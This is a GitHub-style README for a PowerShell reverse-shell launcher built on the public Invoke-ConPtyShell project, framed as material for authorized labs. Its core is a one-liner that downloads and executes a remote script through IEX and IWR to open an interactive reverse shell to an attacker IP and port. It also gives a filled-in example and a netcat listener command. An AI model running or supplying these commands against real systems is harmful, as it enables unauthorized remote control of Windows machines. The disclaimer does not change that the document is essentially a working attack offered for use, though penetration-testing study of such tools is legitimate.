<h1 align="center">Invoke-ConPtyShell Reverse Shell Launcher</h1>

<div align="center">

![Language: PowerShell](https://img.shields.io/badge/Language-PowerShell-5391FE?style=flat-square) ![Target: Windows](https://img.shields.io/badge/Target-Windows-0078D6?style=flat-square) ![Project: Shell Example](https://img.shields.io/badge/Project-Shell%20Example-5B6CFF?style=flat-square)

*A PowerShell example project documenting ConPTY-based reverse-shell research for authorized labs.*

**Developed by [Murat Mehmeti — infinite667](https://github.com/infinite667)**

</div>

---

## Table of Contents

- [Features](#features)
- [Usage](#usage)
- [Listener](#listener)
- [Requirements](#requirements)
- [Credits](#credits)
- [License](#license)
- [Disclaimer](#disclaimer)
- [Researcher](#researcher)

---

---

> A PowerShell example project documenting ConPTY-based reverse-shell research for authorized labs.

A lightweight PowerShell one-liner for downloading and executing **Invoke-ConPtyShell** to establish a fully interactive reverse shell using Windows ConPTY.

> **For authorized security testing and lab environments only.**

## Features

* Fully interactive PowerShell reverse shell
* Uses Windows ConPTY for improved terminal support
* Single-line execution
* No local file required
* Useful for penetration testing labs and red team simulations

---

## Usage

Replace the IP address and port with your listener.

```powershell
IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell <ATTACKER_IP> <PORT>
```

### Example

```powershell
IEX(IWR https://raw.githubusercontent.com/antonioCoco/ConPtyShell/master/Invoke-ConPtyShell.ps1 -UseBasicParsing); Invoke-ConPtyShell 192.168.178.118 33413
```

---

## Listener

Start a listener before executing the command.

Example using Stty and Netcat:

```bash
stty raw -echo; (stty size; cat) | nc -lvnp 33413
```

---

## Requirements

* Windows 10 / Windows Server with ConPTY support
* PowerShell
* Network connectivity to the listener
* Appropriate authorization to perform security testing

---

## Credits

* Original **Invoke-ConPtyShell** project by Antonio Coco:
  https://github.com/antonioCoco/ConPtyShell

---

## License

This repository is provided for educational purposes. Please refer to the original project's license and terms of use where applicable.

## Disclaimer

This project is intended solely for authorized security assessments, penetration testing, educational use, and laboratory environments. Do not use it against systems or networks without explicit permission. The author assumes no responsibility for misuse or damage resulting from the use of this project.

---

## Researcher

<div align="center">

### Murat Mehmeti

**Cybersecurity Research | Penetration Testing | IT & Security**

[![GitHub](https://img.shields.io/badge/GITHUB-INFINITE667-181717?style=for-the-badge&logo=github&logoColor=white&labelColor=555555)](https://github.com/infinite667)

</div>
